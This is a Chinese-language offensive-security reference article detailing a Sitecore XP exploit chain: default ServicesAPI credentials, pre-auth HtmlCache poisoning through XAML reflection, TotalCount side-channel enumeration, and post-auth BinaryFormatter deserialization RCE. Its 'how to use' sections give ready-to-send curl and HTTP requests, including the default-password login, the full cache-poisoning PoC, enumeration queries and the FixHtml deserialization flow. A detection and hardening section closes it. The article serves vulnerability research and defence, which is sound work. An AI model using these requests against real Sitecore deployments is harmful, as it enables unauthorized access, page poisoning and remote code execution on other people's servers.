---
attack_surface: [认证/授权绕过, 缓存/代理逻辑, 编码/序列化滥用]
impact: [远程代码执行, 权限提升, 身份伪造, 信息泄露, 完整性破坏]
risk_level: 严重
prerequisites:
  - 可访问的 Sitecore XP 实例（研究测试版本为 10.4.1 rev. 011628）
  - 能发送任意 HTTP 请求
  - 预认证投毒要求 XAML handler 已注册且可达
  - 后认证 RCE 要求一名具备 Content Editor 权限的用户访问被投毒页面
related_techniques:
  - cache-poisoning
  - dotnet-deserialization
  - default-credentials
  - side-channel-enumeration
difficulty: 高级
tools:
  - curl
  - ysoserial.net
  - YSoNet
---

# Sitecore Experience Platform (XP) — 预认证 HTML 缓存投毒到后认证 RCE

> 关联文档：[Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md) · [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Sitecore Experience Platform（XP）是运行在 IIS 与 .NET 上的企业级 CMS；本文这条链从预认证的 XAML Ajax 反射调用出发，向 HtmlCache 写入任意 HTML（CVE-2025-53693），再让被投毒的页面引导已登录的 Content Editor 进入 FixHtml 流程，最终在 `convertToRuntimeHtml` 的 `BinaryFormatter` 反序列化中执行任意代码（CVE-2025-53691）。链路的每一步都只依赖 Sitecore 自带组件：`sitecore_xaml.ashx` 把 `/-/xaml/` 请求交给 XAML 页面处理，`AjaxScriptManager` 按表单字段反射调用 `Sitecore.*` 控件方法；`WebControl.AddToCache` 把 HTML 写入按站点划分的 HtmlCache；Content Editor 的 EditHtml/FixHtml 对话框调用 `ConvertWebControls`，对 `{iframeId}_inner` 元素的 base64 值做反序列化。本文名词：**ItemService（SSC）** 是 `/sitecore/api/ssc/` 下的 REST 服务；**XAML handler** 指 `web.config` 注册的 `sitecore_xaml.ashx`；**HtmlCache** 是 Sitecore 的输出缓存；**ServicesAPI** 是安装包预置的无角色账号 `sitecore\ServicesAPI`，默认口令 `b`。

## 1.1 攻击面

| 组件 / 路径 | 暴露的入口 | 在链中的角色 |
|---|---|---|
| `/sitecore/admin/login.aspx` | admin 站点登录页 | 用默认 ServicesAPI 凭据换取 `.AspNet.Cookies` 会话 |
| `/sitecore/api/ssc/auth/login` | ItemService 登录接口 | 默认口令的凭据 oracle（仅 HTTPS，200/403） |
| `/sitecore/api/ssc/item`、`/sitecore/api/ssc/item/search` | ItemService 查询接口 | 枚举可缓存条目与 vary by 维度；`TotalCount` 侧信道 |
| `/-/xaml/Sitecore.Shell.Xaml.WebControl` | 预认证 XAML handler | 反射调用 `AddToCache`，任意写入 HtmlCache |
| HtmlCache | 站点级输出缓存 | 存放投毒 HTML，等待已登录用户命中 |
| Content Editor、`EditHtml.aspx`、`FixHtml.aspx` | 后认证编辑界面 | 触发 `convertToRuntimeHtml` 与 `BinaryFormatter` 反序列化 |

具体的 handler、控件 ID、权限与缓存键会随部署变化；下面各节的路径与标识应以目标实际响应为准。

## 1.2 分类依据

这条链横跨四个缺陷，按信任边界与触发时机归类：

- **认证/授权绕过** —— CVE-2025-34509：`Sitecore.Core.dacpac` 预置的 `sitecore\ServicesAPI` / `b` 在 admin 站点登录后可取得有效 `.AspNet.Cookies`，该会话绕过 `/sitecore/shell`、`/sitecore/admin`、`App_Config` 的 IIS 授权。入口是默认凭据，不是代码缺陷。
- **缓存/代理逻辑** —— CVE-2025-53693：预认证 XAML Ajax 反射调用 `Sitecore.Web.UI.WebControl.AddToCache`，可写入任意 HtmlCache 键；这属于缓存写入原语，本身不改文件也不执行命令。
- **信息泄露** —— CVE-2025-53694：受限身份下 ItemService 的 `Results` 为空，但 `TotalCount` 仍可能反映 ACL 之前的 Solr 命中，形成逐位收敛的侧信道。
- **编码/序列化滥用** —— CVE-2025-53691：`convertToRuntimeHtml` 流水线中的 `ConvertWebControls` 对 `{iframeId}_inner` 的 base64 值调用 `BinaryFormatter` 反序列化，构成后认证 RCE。

厂商修复为 KB1003667 与 KB1003734（2025 年 6/7 月）[[2]](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003667) [[3]](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003734)。三个 CVE 记录覆盖不同产品/版本范围，需分别评估 CVE-2025-53691、CVE-2025-53693 与 CVE-2025-53694 [[4]](https://nvd.nist.gov/vuln/detail/CVE-2025-53691) [[5]](https://nvd.nist.gov/vuln/detail/CVE-2025-53693) [[6]](https://nvd.nist.gov/vuln/detail/CVE-2025-53694)；研究测试版本为 Sitecore XP 10.4.1 rev. 011628，不能由该版本推断其他 CVE 的影响范围 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

Sitecore 的入口有一组稳定的路径特征：`/sitecore/` 路径族、`/sitecore/admin/login.aspx`、`/-/xaml/` 与 `/sitecore/api/ssc/`。能打开 admin 登录页，说明目标存在 admin 站点，这是默认凭据路径的入口。

ItemService 的暴露状态可用 `GET /sitecore/api/ssc/item` 快速判读：404 且响应体是 Sitecore 错误体，说明匿名可达；403 说明被拦截或需要认证。完整判读与后续 search 查询见 0x06。

版本判断需要以 Sitecore 官方公告为准：三个 CVE 的受影响/修复版本各不相同，单一版本号不能代替逐项核对。研究目标为 XP 10.4.1 rev. 011628，但它只说明该部署的基线，不说明其他部署或产品的暴露情况 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)。

## 2.2 前置条件与限制

**默认 ServicesAPI 凭据**

- 凭据来自 Sitecore XP 10.1 至 10.4 安装包对 `Sitecore.Core.dacpac` 的初始化；口令被更改、账号被移除或安装形态不同时，登录不成立 [[7]](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)。
- Admin 站点必须可达；shell 站点会因数据库配置拒绝该用户，不能把 shell 的失败当作凭据无效。
- ItemService 登录只走 HTTPS [[9]](https://doc.sitecore.com/xp/en/developers/105/sitecore-experience-manager/the-restful-api-for-the-itemservice.html)；接口默认只接受 loopback 请求，远程可达本身是暴露条件 [[7]](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)。
- 账号无角色：拿到有效会话不等于具备 shell 或 Content Editor 的应用角色权限。

**预认证 XAML 投毒**

- `web.config` 中必须保留 `sitecore_xaml.ashx` 的注册，且 `/-/xaml/` 路径可达；handler 被移除或被网关拦截时原语不可用。
- `__SOURCE` 必须命中部署中 `xmlcontrol:GlobalHeader` 的实际 clientID；静态 XAML 派生的 ID 通常稳定，但不同部署可能变化。
- 目标控件的缓存必须开启（`Cacheable`、站点 `CacheHtml`），且缓存键已知；键不匹配时写入落在别的键上。

**后认证 RCE**

- 需要一名已登录且具备 Content Editor 权限的用户，以及可用的 EditHtml/FixHtml 对话框。
- `BinaryFormatter` 必须可用；补丁移除或限制该类型后，反序列化触发点失效。
- 投毒 HTML 需要实际驱动编辑者进入 FixHtml 流程，CSP 与浏览器行为会影响这一步。

---

# 0x03 默认 ServicesAPI 凭据与认证绕过（CVE-2025-34509）

## 3.1 默认口令、admin 站点登录与 ItemService 登录

### 3.1.1 机制

Sitecore XP 10.1 至 10.4 的安装包会用 `Sitecore.Core.dacpac` 初始化数据库；该文件创建 `sitecore\ServicesAPI` 用户，口令为 `b` [[7]](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)。这个账号没有任何角色，但在受影响的部署上仍能建立已认证会话。

- **admin 站点登录**：正常 shell 登录会拒绝该用户，因为 `shell` 站点使用 `core` 数据库。`admin` 站点（`/sitecore/admin`，登录页 `/sitecore/admin/login.aspx`）没有 database 属性，因此在该站点认证可以成功，并写入有效的 `.AspNet.Cookies` cookie。该会话能通过 IIS 对 `/sitecore/shell`、`/sitecore/admin`、`App_Config` 等匿名不可达路径的授权规则。这是 CVE-2025-34509 [[8]](https://horizon3.ai/attack-research/vulnerabilities/cve-2025-34509/)。
- **ItemService 登录**：`POST /sitecore/api/ssc/auth/login` 接受包含 `domain`、`username`、`password` 的 JSON 请求体；该接口只通过 HTTPS 响应，成功返回 `200`、失败返回 `403`，因此可当作快速凭据 oracle [[9]](https://doc.sitecore.com/xp/en/developers/105/sitecore-experience-manager/the-restful-api-for-the-itemservice.html)。ItemService 默认只接受 loopback 请求，但 watchTowr 经常观察到它暴露在所有接口上 [[7]](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)。

这个身份就是下文 0x07 侧信道中的受限账号。

### 3.1.2 怎么用（payload 原样）

以下请求用默认凭据登录并打印状态码，`-c sc.jar` 保存会话 cookie：

```bash
curl -sk -o /dev/null -w '%{http_code}\n' -c sc.jar -H 'Content-Type: application/json' \
  -d '{"domain":"sitecore","username":"ServicesAPI","password":"b"}' \
  https://sitecore.target/sitecore/api/ssc/auth/login
```

`200` 表示凭据有效且 ItemService 可达；`403` 表示认证失败或接口拒绝。

### 3.1.3 条件与失败场景

- 默认凭据只存在于用该 dacpac 初始化且未改口令的 10.1–10.4 部署；口令已轮换或账号已删除时登录失败。
- shell 站点登录失败是预期行为，应改用 admin 站点登录；把 shell 的拒绝误判为凭据无效会漏掉该路径。
- ItemService 登录只走 HTTPS；明文 HTTP 不会给出同样的 200/403 oracle。
- ItemService 默认 loopback-only；外部不可达时，该 oracle 不可用，但 admin 站点登录仍可能成立。
- 账号无角色：会话通过 IIS 路径授权不等于拥有 shell 或 Content Editor 的应用角色权限。
- CVE-2025-34509 的受影响与修复版本需按 Sitecore 公告核对；KB1003667 的 Reference Number 已包含 CVE-2025-34509 [[2]](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003667)，Horizon3 分析见 [[8]](https://horizon3.ai/attack-research/vulnerabilities/cve-2025-34509/)。

---

# 0x04 预认证原语：XAML Ajax 反射写入 HtmlCache（CVE-2025-53693）

## 4.1 `sitecore_xaml.ashx` 的反射派发

### 4.1.1 机制

入口是 `web.config` 中注册的预认证 XAML handler [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)：

```xml
<add verb="*" path="sitecore_xaml.ashx" type="Sitecore.Web.UI.XamlSharp.Xaml.XamlPageHandlerFactory, Sitecore.Kernel" name="Sitecore.XamlPageRequestHandler" />
```

通过以下路径访问：

```http
GET /-/xaml/Sitecore.Shell.Xaml.WebControl
```

控件树包含 `AjaxScriptManager`；在处理事件请求时，它读取攻击者可控的表单字段，并对目标控件反射调用方法：

```csharp
// AjaxScriptManager.OnPreRender
string clientId = page.Request.Form["__SOURCE"];      // target control
string text     = page.Request.Form["__PARAMETERS"];  // Method("arg1", "arg2")
...
Dispatch(clientId, text);

// eventually → DispatchMethod(control, parameters)
MethodInfo m = ReflectionUtil.GetMethodFiltered<ProcessorMethodAttribute>(this, e.Method, e.Parameters, true);
if (m != null) m.Invoke(this, e.Parameters);

// Alternate branch for XML-based controls
if (control is XmlControl && AjaxScriptManager.DispatchXmlControl(control, args)) {...}
```

关键观察：XAML 页面包含一个 `XmlControl` 实例（`xmlcontrol:GlobalHeader`）。`Sitecore.XmlControls.XmlControl` 继承自 `Sitecore.Web.UI.WebControl`（Sitecore 类），能通过 `ReflectionUtil.Filter` 的允许列表（`Sitecore.*`），从而解锁 `Sitecore.Web.UI.WebControl` 上的方法。

用于投毒的方法：

```csharp
// Sitecore.Web.UI.WebControl
protected virtual void AddToCache(string cacheKey, string html) {
  HtmlCache c = CacheManager.GetHtmlCache(Sitecore.Context.Site);
  if (c != null) c.SetHtml(cacheKey, html, this._cacheTimeout);
}
```

因为可以定位 `xmlcontrol:GlobalHeader` 并按名称调用 `Sitecore.Web.UI.WebControl` 的方法，就得到预认证的任意 HtmlCache 写入原语。

### 4.1.2 怎么用（payload 原样）

完整 PoC（CVE-2025-53693）：

```http
POST /-/xaml/Sitecore.Shell.Xaml.WebControl HTTP/2
Host: target
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=AddToCache("wat","<html><body>pwn</body></html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

要点：

- `__SOURCE` 是 `Sitecore.Shell.Xaml.WebControl` 内 `xmlcontrol:GlobalHeader` 的 clientID；由于派生自静态 XAML，它通常稳定为 `ctl00_ctl00_ctl05_ctl03` 这类值。
- `__PARAMETERS` 的格式是 `Method("arg1","arg2")`。
- `__ISEVENT=1` 把请求标记为事件请求。

### 4.1.3 条件与失败场景

- handler 必须已在 `web.config` 注册且路径可达；被移除、被网关拦截或返回 404 时，原语不可用。
- `__SOURCE` 必须与部署中的实际 clientID 一致；静态 XAML 派生值通常稳定，但不同部署可能不同，错误 ID 不会派发到目标控件。
- 派发的方法必须通过 `ReflectionUtil` 的允许列表（`Sitecore.*`）；非 Sitecore 类型的方法不会解锁。
- 该请求的响应不代表投毒结果：原语是写入缓存，成功与否要按目标键读取页面验证（见 0x05）。
- 研究目标为 XP 10.4.1 rev. 011628，CVE-2025-53693 的实际受影响版本需按公告核对 [[5]](https://nvd.nist.gov/vuln/detail/CVE-2025-53693)。

---

# 0x05 投毒目标：缓存键构造

## 5.1 `GetCacheKey()` 与定向投毒

### 5.1.1 机制

Sitecore 控件常用的 HtmlCache 键构造如下 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)：

```csharp
public virtual string GetCacheKey(){
  SiteContext site = Sitecore.Context.Site;
  if (this.Cacheable && (site == null || site.CacheHtml) && !this.SkipCaching()){
    string key = this.CachingID.Length > 0 ? this.CachingID : this.CacheKey;
    if (key.Length > 0){
      string k = key + "_#lang:" + Language.Current.Name.ToUpperInvariant();
      if (this.VaryByData)        k += ResolveDataKeyPart();
      if (this.VaryByDevice)      k += "_#dev:"   + Sitecore.Context.GetDeviceName();
      if (this.VaryByLogin)       k += "_#login:" + Sitecore.Context.IsLoggedIn;
      if (this.VaryByUser)        k += "_#user:"  + Sitecore.Context.GetUserName();
      if (this.VaryByParm)        k += "_#parm:"  + this.Parameters;
      if (this.VaryByQueryString && site?.Request != null)
                                   k += "_#qs:"   + MainUtil.ConvertToString(site.Request.QueryString, "=", "&");
      if (this.ClearOnIndexUpdate) k += "_#index";
      return k;
    }
  }
  return string.Empty;
}
```

键的组成：基串取 `CachingID`，为空时取 `CacheKey`；随后总是附加 `_#lang:<语言>`。之后按控件开关追加：`VaryByData` 通过 `ResolveDataKeyPart()` 追加数据相关键段，`_#dev:`（设备）、`_#login:`（是否登录）、`_#user:`（用户名）、`_#parm:`（控件参数）、`_#qs:`（查询串）、`_#index`（索引更新时清除）依次按开关拼接。`Cacheable` 为假、站点 `CacheHtml` 为假或 `SkipCaching()` 为真时，`GetCacheKey()` 返回空串，该控件不写缓存。

`AddToCache` 用 `CacheManager.GetHtmlCache(Sitecore.Context.Site)` 取当前站点的 HtmlCache，并以 `_cacheTimeout` 作为缓存时长写入。

缓存键的对齐与命中范围属于通用缓存投毒问题，方法可参考 [Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md)；Sitecore 的特殊之处在于键由 `GetCacheKey()` 在服务端拼装，必须逐维度匹配。

### 5.1.2 怎么用（payload 原样）

针对已知 sublayout 的定向投毒示例：

```text
__PARAMETERS=AddToCache("/layouts/Sample+Sublayout.ascx_%23lang:EN_%23login:False_%23qs:_%23index","<html>…attacker HTML…</html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

键中的 `#` 在请求里写作 `%23`，即百分号编码；服务端解码后得到 `_#lang:`、`_#login:` 等键段，与 `GetCacheKey()` 拼出的字符串一致。示例使用 `/layouts/Sample+Sublayout.ascx` 作为占位名，并给出 `EN`、`login:False`、空查询串、`_#index` 四个维度；实际键必须替换为目标上真实存在、且与受害者将请求的页面完全对齐的值。

### 5.1.3 条件与失败场景

- 键必须与目标控件的真实 `GetCacheKey()` 输出逐字符一致（基串、语言、各 vary 维度的顺序与取值）；任一维度不符，写入落在别的键上。
- 示例中的 `Sample+Sublayout.ascx` 是占位名，需通过 0x06 或 0x07 枚举出真实键。
- 站点关闭 HTML 缓存或控件 `Cacheable` 为假时，键为空，投毒不成立。
- 缓存作用域是 `Sitecore.Context.Site`；写到一个站点不会命中另一个站点。
- 缓存按 `_cacheTimeout` 过期；投毒与受害者请求之间的时间窗受 TTL 限制。

---

# 0x06 枚举可缓存条目与 vary by 维度

## 6.1 通过 ItemService 搜索

### 6.1.1 机制

当 ItemService 被匿名暴露时，可以用它枚举可缓存组件，进而推导精确键 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)；ItemService 的 REST 文档见 [[9]](https://doc.sitecore.com/xp/en/developers/105/sitecore-experience-manager/the-restful-api-for-the-itemservice.html)。

快速探测的判读：`GET /sitecore/api/ssc/item` 返回 404 且响应体是 Sitecore 错误体，说明匿名可达；返回 403 说明被拦截或需要认证。

列表查询使用 `/sitecore/api/ssc/item/search`，`term=layouts` 检索布局条目；结果中的 `Path`、`Cacheable`、`VaryByDevice`、`VaryByLogin`、`ClearOnIndexUpdate` 字段直接对应缓存键的基串与维度。设备名可以用 `_templatename:Device` 枚举。

### 6.1.2 怎么用（payload 原样）

```http
GET /sitecore/api/ssc/item
// 404 Sitecore error body → exposed (anonymous)
// 403 → blocked/auth required
```

```http
GET /sitecore/api/ssc/item/search?term=layouts&fields=&page=0&pagesize=100
```

```http
GET /sitecore/api/ssc/item/search?term=_templatename:Device&fields=ItemName&page=0&pagesize=100
```

`term=layouts` 的返回中关注上述字段；`fields=` 为空表示使用默认字段集。设备名查询把 `fields` 限制为 `ItemName`，减少无关数据。

### 6.1.3 条件与失败场景

- 匿名暴露不是默认状态：ItemService 默认只接受 loopback；从外部探测不可达时，先确认是否被网关限制。
- 404 的判读依据是响应体为 Sitecore 错误体；通用 404（非 Sitecore）不能作为暴露证据。
- 搜索结果的可见范围取决于 ItemService 的运行身份与 ACL；受限身份下列表可能为空（见 0x07）。
- 枚举的请求量与翻页次数受索引规模影响；对生产目标需要限速。
- 字段值要与 0x05 的键构造对应：`Path` / `CachingID` 提供基串，`VaryBy*` 决定追加维度。

---

# 0x07 受限身份下的侧信道枚举（CVE-2025-53694）

## 7.1 `TotalCount` 通配符收敛

### 7.1.1 机制

即使 ItemService 以受限账号（如 ServicesAPI）运行、`Results` 返回空数组，`TotalCount` 仍可能反映 ACL 之前的 Solr 命中 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)。因此可以用通配符逐位收敛条目组与设备名，观察 `TotalCount` 的变化来映射内部内容与设备：

### 7.1.2 怎么用（payload 原样）

```text
GET /sitecore/api/ssc/item/search?term=%2B_templatename:Device;%2B_group:a*&fields=&page=0&pagesize=100&includeStandardTemplateFields=true
→ "TotalCount": 3
GET /...term=%2B_templatename:Device;%2B_group:aa*
→ "TotalCount": 2
GET /...term=%2B_templatename:Device;%2B_group:aa30d078ed1c47dd88ccef0b455a4cc1*
→ narrow to a specific item
```

查询中的 `+` 编码为 `%2B`；`;` 按示例原样保留（不编码）。`_group:a*` 匹配以 `a` 开头的组，`aa*` 继续收敛，最后用完整 id 前缀定位具体条目。

### 7.1.3 条件与失败场景

- 前提是 ItemService 可达，并以受限身份（如 ServicesAPI）运行；匿名直接可读时不走这条路径。
- `TotalCount` 必须在 ACL 之前计算才会泄漏；若实现先按 ACL 过滤再计数，侧信道不成立。
- 收敛需要逐字符尝试：`a*` → `aa*` → ……，请求量随标识长度增长；对生产目标需要限速并评估噪声。
- `_group` 字段的含义与通配符语法由 Solr 查询决定；`+` 必须编码为 `%2B`，`;` 按示例原样保留。
- 该原语给出条目组、id 前缀与数量，不直接给出名称映射；名称仍需结合其他查询或页面观察。
- CVE-2025-53694 的受影响版本需按公告核对 [[6]](https://nvd.nist.gov/vuln/detail/CVE-2025-53694)。

---

# 0x08 后认证 RCE：convertToRuntimeHtml 中的 BinaryFormatter（CVE-2025-53691）

## 8.1 FixHtml 触发的反序列化

### 8.1.1 机制

反序列化 sink 位于 `Sitecore.Convert` [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)：

```csharp
// Sitecore.Convert
byte[] b = Convert.FromBase64String(data);
return new BinaryFormatter().Deserialize(new MemoryStream(b));
```

`convertToRuntimeHtml` 流水线步骤 `ConvertWebControls` 会查找 id 为 `{iframeId}_inner` 的元素，将其 `value` 做 base64 解码并反序列化，再把结果字符串注入 HTML：

```csharp
HtmlNode inner = doc.SelectSingleNode("//*[@id='"+id+"_inner']");
string text2   = inner?.GetAttributeValue("value", "");
if (text2.Length > 0)
  htmlNode2.InnerHtml = StringUtil.GetString(Sitecore.Convert.Base64ToObject(text2) as string);
```

FixHtml 对话框调用 `convertToRuntimeHtml`，因此到达该对话框即可触发 sink。

### 8.1.2 怎么用（payload 原样）

触发需要已认证的 Content Editor 权限。以下流程不依赖 UI 点击，端到端走完 FixHtml：

```http
// 1) Start Content Editor
GET /sitecore/shell/Applications/Content%20Editor.aspx

// 2) Load malicious HTML into EditHtml session (XAML event)
POST /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.EditHtml.aspx
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=edithtml:fix&...&ctl00$ctl00$ctl05$Html=
<html>
  <iframe id="test" src="poc" value="poc"></iframe>
  <test id="test_inner" value="BASE64_GADGET"></test>
</html>

// 3) Server returns a session handle (hdl) for FixHtml
{"command":"ShowModalDialog","value":"/sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.FixHtml.aspx?hdl=..."}

// 4) Visit FixHtml to trigger ConvertWebControls → deserialization
GET /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.FixHtml.aspx?hdl=...
```

步骤说明：1）打开 Content Editor；2）在 EditHtml 的 XAML 事件中写入恶意 HTML，其中 `test_inner` 的 `value` 放 base64 gadget；3）服务端返回带 `hdl` 的 FixHtml 地址；4）访问该地址，`ConvertWebControls` 反序列化 gadget。

gadget 用 ysoserial.net / YSoNet 以 `BinaryFormatter` 生成，要求反序列化结果是一个字符串；反序列化副作用执行后，返回的字符串内容被 `ConvertWebControls` 写入 HTML。BinaryFormatter 的 gadget 链选择与 ysoserial.net 用法见 [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)。

### 8.1.3 条件与失败场景

- 需要已认证且具备 Content Editor 权限的会话；低权限或仅 ServicesAPI 无角色账号不满足该前提。
- EditHtml 会话必须返回 `hdl`；没有有效句柄时，FixHtml 无法定位待处理内容。
- `BinaryFormatter` 必须可用；补丁移除或限制该类型后，触发点失效。
- gadget 的 .NET 版本、可用链与命令需按目标环境选择；示例中的 `BASE64_GADGET` 是占位符。
- 反序列化在 Sitecore app pool 身份下执行；权限取决于 pool 账号。
- CVE-2025-53691 的实际受影响/修复版本按公告核对 [[4]](https://nvd.nist.gov/vuln/detail/CVE-2025-53691)。

---

# 0x09 完整攻击链

## 9.1 三阶段链路

1. 预认证攻击者通过 XAML 的 `AjaxScriptManager` 反射调用 `WebControl.AddToCache`，向 HtmlCache 写入任意 HTML [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)。
2. 被投毒 HTML 下发 JavaScript，引导已登录的 Content Editor 用户走 FixHtml 流程。
3. FixHtml 页面触发 `convertToRuntimeHtml` → `ConvertWebControls`，用 `BinaryFormatter` 反序列化攻击者控制的 base64，以 Sitecore app pool 身份执行任意代码。

## 9.2 链路依赖与时序

| 阶段 | 前提 | 失败点 |
|---|---|---|
| 1. 投毒 | XAML handler 可达；已知目标缓存键；站点与控件开启缓存 | handler 被禁用；键不匹配；缓存关闭或已过期 |
| 2. 引导 | 受害者已登录且具备 Content Editor 权限；投毒页面命中其将访问的键；浏览器执行 JS | 无编辑者访问；CSP 拦截；键与页面不一致 |
| 3. 触发 | FixHtml/EditHtml 可用；`hdl` 有效；`BinaryFormatter` 与 gadget 兼容 | 对话框被移除；句柄失效；反序列化被拦截 |

三个阶段是串联的：任一环失效整链不成立。第 1 步与第 2 步之间受缓存 TTL 约束；第 2 步依赖投毒 HTML 在编辑者浏览器中执行脚本，CSP 与浏览器行为会直接影响这一步。

---

# 0x0A 防御与工具

## A.1 检测

| 检测点 | 观测特征 | 说明 |
|---|---|---|
| 预认证 XAML | 请求 `/-/xaml/Sitecore.Shell.Xaml.WebControl`，带 `__ISEVENT=1`、可疑 `__SOURCE` 与 `__PARAMETERS=AddToCache(...)` | 正常编辑流量也会使用 XAML 事件，需建立基线后判断 |
| ItemService 探测 | `/sitecore/api/ssc` 通配符查询激增；`TotalCount` 大而 `Results` 为空 | 对应 0x06 与 0x07 |
| 反序列化尝试 | `EditHtml.aspx` 之后紧跟 `FixHtml.aspx?hdl=...`；HTML 字段含超长 base64 | 对应 0x08 |
| 默认凭据登录 | `/sitecore/api/ssc/auth/login` 成功返回 200；admin 登录页出现 ServicesAPI 会话 | 对应 0x03，命中后按账号已被接管处理 |

日志采集点：IIS 访问日志（URL、状态码、请求体大小、User-Agent）与 Sitecore 自身日志。对 `/-/xaml/` 与 `/sitecore/api/ssc` 的异常模式做基线告警；正常 XAML 编辑流量与攻击流量的区别在于 `__PARAMETERS` 是否包含 `AddToCache(` 以及 `__SOURCE` 是否指向非当前操作的控件。

## A.2 加固

- 按部署的产品与版本应用 Sitecore 修复：KB1003667 与 KB1003734（2025 年 6/7 月）[[2]](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003667) [[3]](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003734)；CVE 覆盖范围不同，逐项核对 [[1]](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)。
- 在不影响合法编辑流程的前提下，限制或禁用不需要的预认证 XAML handler：从 `web.config` 移除 `Sitecore.XamlPageRequestHandler` 的注册，或在 IIS/反向代理层拒绝 `/-/xaml/`；严格校验派发的方法与参数；对 `/-/xaml/` 监控并限速。
- 移除或替换 `BinaryFormatter`；限制 `convertToRuntimeHtml` 的访问，或对 HTML 编辑流程实施强服务端校验。
- 把 `/sitecore/api/ssc` 限制到 loopback 或已认证角色；避免会泄漏 `TotalCount` 的 impersonation 模式。
- 为 Content Editor 用户启用 MFA 与最小权限；审查 CSP，降低缓存投毒页面用 JS 引导用户的影响。
- 处置默认凭据：在确认不会破坏安全模型的前提下，更改或移除 `sitecore\ServicesAPI` 的口令，确认安装后不再保留 `b`；watchTowr 提醒 Sitecore 文档称默认账号不应更改、改动可能影响其他安全区域 [[7]](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)。

## A.3 工具

- **curl**：复现 ItemService 登录 oracle、XAML 投毒请求与枚举查询，见 3.1.2、4.1.2、6.1.2。
- **ysoserial.net / YSoNet**：为 `BinaryFormatter` 生成 base64 gadget；要求反序列化返回字符串，见 8.1.2。

## 参考资料

- [1] [watchTowr Labs — Cache Me If You Can: Sitecore Experience Platform Cache Poisoning to RCE](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)
- [2] [Sitecore KB1003667 — Security patch](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003667)
- [3] [Sitecore KB1003734 — Security patch](https://support.sitecore.com/kb?id=kb_article_view&sysparm_article=KB1003734)
- [4] [NVD — CVE-2025-53691](https://nvd.nist.gov/vuln/detail/CVE-2025-53691)
- [5] [NVD — CVE-2025-53693](https://nvd.nist.gov/vuln/detail/CVE-2025-53693)
- [6] [NVD — CVE-2025-53694](https://nvd.nist.gov/vuln/detail/CVE-2025-53694)
- [7] [watchTowr Labs — Is b For Backdoor? Pre-Auth RCE Chain In Sitecore Experience Platform](https://labs.watchtowr.com/is-b-for-backdoor-pre-auth-rce-chain-in-sitecore-experience-platform/)
- [8] [Horizon3.ai — CVE-2025-34509, Sitecore hardcoded ServicesAPI credentials](https://horizon3.ai/attack-research/vulnerabilities/cve-2025-34509/)
- [9] [Sitecore Docs — The RESTful API for the ItemService](https://doc.sitecore.com/xp/en/developers/105/sitecore-experience-manager/the-restful-api-for-the-itemservice.html)